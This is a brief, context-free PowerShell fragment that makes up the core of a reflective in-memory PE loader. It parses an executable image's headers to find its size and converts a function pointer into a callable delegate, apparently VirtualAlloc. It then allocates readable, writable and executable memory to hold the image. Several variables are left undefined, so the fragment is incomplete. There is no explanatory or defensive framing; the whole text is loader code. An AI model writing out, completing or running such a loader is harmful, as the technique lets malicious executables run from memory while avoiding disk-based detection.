$m=[Runtime.InteropServices.Marshal]
$pe=[BitConverter]::ToInt32($img,60)
$opt=$pe+24
$size=[BitConverter]::ToUInt32($img,$opt+56)
$bind=$m::GetDelegateForFunctionPointer([IntPtr]$addr,$type)
$mem=$bind.Invoke([IntPtr]::Zero,$size,12288,64)
